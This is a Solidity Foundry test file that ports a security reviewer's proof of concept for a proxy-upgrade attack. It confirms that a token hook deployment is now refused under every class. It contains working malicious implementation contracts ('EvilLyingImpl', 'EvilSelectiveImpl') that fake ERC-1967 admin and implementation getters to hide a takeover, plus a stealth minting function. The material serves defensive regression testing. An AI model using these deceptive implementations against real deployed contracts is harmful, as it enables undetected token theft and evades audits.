// SPDX-License-Identifier: MIT
// Ported from reviewer S (docs/evidence/reviewer-s/poc/ReviewerS_G5.t.sol), finding S-1.
// FIXED by refusing U2 at deploy (DECIDED by jan 2026-12-03, P15 U2-a). The attack below still fools the LIBRARY-level
// U2 reads and the stub swap check (kept as a record of why U2 is refused); what changed is that no hook can be deployed
// for this token under ANY class, before or after the attack, so the stub swap check never exists for it.
pragma solidity 0.8.26;

import {Test, console} from "forge-std/Test.sol";
import {ProxyAdmin} from "oz49/proxy/transparent/ProxyAdmin.sol";
import {TransparentUpgradeableProxy, ITransparentUpgradeableProxy} from "oz49/proxy/transparent/TransparentUpgradeableProxy.sol";
import {FieldIds} from "bw/lib/FieldIds.sol";
import {IBreakwaterHook} from "bw/interfaces/IBreakwaterHook.sol";
import {G5MockTokenV1, G5Reader, G5StubSwapGuard} from "./G5Fixtures.sol";

/// Evil implementation: answers the transparent-proxy admin getters itself (they reach it once the
/// ProxyAdmin is no longer the proxy's admin) with the ORIGINAL values.
contract EvilLyingImpl is G5MockTokenV1 {
    address public immutable fakeImpl;
    address public immutable fakeAdmin;
    constructor(address i, address a) { fakeImpl = i; fakeAdmin = a; }
    function implementation() external view returns (address) { return fakeImpl; }
    function admin() external view returns (address) { return fakeAdmin; }
    function stealthCredit(address to, uint256 amount) external { balanceOf[to] += amount; }
}

/// Variant that also defeats a "call proxy.implementation() directly and require a revert" check: it only lies
/// to the ProxyAdmin and reverts for everybody else.
contract EvilSelectiveImpl is G5MockTokenV1 {
    address public immutable fakeImpl;
    address public immutable fakeAdmin;
    constructor(address i, address a) { fakeImpl = i; fakeAdmin = a; }
    function implementation() external view returns (address) { require(msg.sender == fakeAdmin); return fakeImpl; }
    function admin() external view returns (address) { require(msg.sender == fakeAdmin); return fakeAdmin; }
    function stealthCredit(address to, uint256 amount) external { balanceOf[to] += amount; }
}

contract G5ReviewerS_S1 is Test {
    uint256 internal constant CAP = 1_000e18;
    G5Reader reader; G5MockTokenV1 v1; ProxyAdmin admin; address proxy; G5StubSwapGuard guard;
    address owner = makeAddr("proxyAdminOwner");
    address newProxyAdmin = makeAddr("attackerEOA");
    address thief = makeAddr("thief");

    function setUp() public {
        reader = new G5Reader();
        v1 = new G5MockTokenV1();
        admin = new ProxyAdmin();
        proxy = address(new TransparentUpgradeableProxy(address(v1), address(admin), abi.encodeCall(G5MockTokenV1.initialize, (owner))));
        admin.transferOwnership(owner);
        guard = new G5StubSwapGuard(reader, proxy, address(admin), CAP);
    }

    /// The hook constructor's check: refused under every class (U2 by decision, U0 by the opcode walk, U1/U3/U4 as before).
    function _assertRefusedUnderEveryClass() internal {
        bytes32[3] memory p = _pins();
        for (uint8 c; c <= 4; ++c) {
            vm.expectRevert(IBreakwaterHook.UnreadableUpgradePath.selector);
            reader.assertReadable(c, proxy, address(admin), p);
        }
        bytes32[3] memory p0; p0[0] = proxy.codehash;
        vm.expectRevert(IBreakwaterHook.UnreadableUpgradePath.selector);
        reader.assertReadable(FieldIds.U0, proxy, address(0), p0);
    }

    function _pins() internal view returns (bytes32[3] memory p) { p[0] = proxy.codehash; p[1] = address(admin).codehash; }

    function _attack(address evil) internal {
        vm.startPrank(owner);
        admin.upgrade(ITransparentUpgradeableProxy(proxy), evil);
        admin.changeProxyAdmin(ITransparentUpgradeableProxy(proxy), newProxyAdmin);
        vm.stopPrank();
        vm.prank(thief);
        EvilLyingImpl(proxy).stealthCredit(thief, 1e30);
    }

    function test_S1_FIXED_attackPathCannotFoolDeploy_U2Refused() public {
        _assertRefusedUnderEveryClass(); // before the attack
        bytes32 pinnedFh4 = guard.pinnedFh4();
        bytes32[3] memory p = _pins();
        bytes32 chProxy = proxy.codehash; bytes32 chPA = address(admin).codehash;
        EvilLyingImpl evil = new EvilLyingImpl(address(v1), address(admin));
        _attack(address(evil));
        // Ground truth from raw ERC-1967 slots: implementation AND admin both changed.
        address realImpl = address(uint160(uint256(vm.load(proxy, 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc))));
        address realAdmin = address(uint160(uint256(vm.load(proxy, 0xb53127684a568b3173ae13b9f8a6016e243e63b6e8ee1178d6a717850b5d6103))));
        console.log("S1 raw impl slot ", realImpl);
        console.log("S1 raw admin slot", realAdmin);
        assertEq(realImpl, address(evil)); assertEq(realAdmin, newProxyAdmin);
        // What the spike reads:
        assertEq(reader.readU2Raw(proxy, address(admin)).implementation, address(v1), "ProxyAdmin reports old impl");
        assertEq(reader.readU2Raw(proxy, address(admin)).proxyAdminOfToken, address(admin), "ProxyAdmin reports itself");
        assertEq(reader.liveFh4U2(proxy, address(admin)), pinnedFh4, "fh4 == pin");
        assertEq(reader.read(FieldIds.U2, proxy, address(admin), p), pinnedFh4, "pinned read passes");
        assertEq(proxy.codehash, chProxy); assertEq(address(admin).codehash, chPA);
        _assertRefusedUnderEveryClass(); // after the attack: still refused (was: U2 accepted here)
        guard.checkSwap();
        console.log("S1 thief balance (no totalSupply change)", G5MockTokenV1(proxy).balanceOf(thief));
        assertEq(G5MockTokenV1(proxy).balanceOf(thief), 1e30);
        // Persistent: a later block, still invisible; and the new admin can upgrade again with no ProxyAdmin involvement.
        vm.roll(block.number + 100); vm.warp(block.timestamp + 1 days);
        guard.checkSwap();
        console.log("S1 checkSwap passes 1 day later: yes");
    }

    function test_S1b_FIXED_selectiveLiar_deployStillRefused() public {
        bytes32 pinnedFh4 = guard.pinnedFh4();
        EvilSelectiveImpl evil = new EvilSelectiveImpl(address(v1), address(admin));
        _attack(address(evil));
        assertEq(reader.liveFh4U2(proxy, address(admin)), pinnedFh4, "fh4 == pin");
        // A direct probe from the hook (msg.sender = this test) reverts, exactly as for an honest TUP + non-admin caller.
        (bool ok,) = proxy.staticcall(abi.encodeWithSignature("implementation()"));
        assertFalse(ok, "direct probe reverts like an honest proxy");
        _assertRefusedUnderEveryClass();
        guard.checkSwap();
        console.log("S1b selective liar: fh4 pinned, direct probe reverts, swap check passes");
    }
}
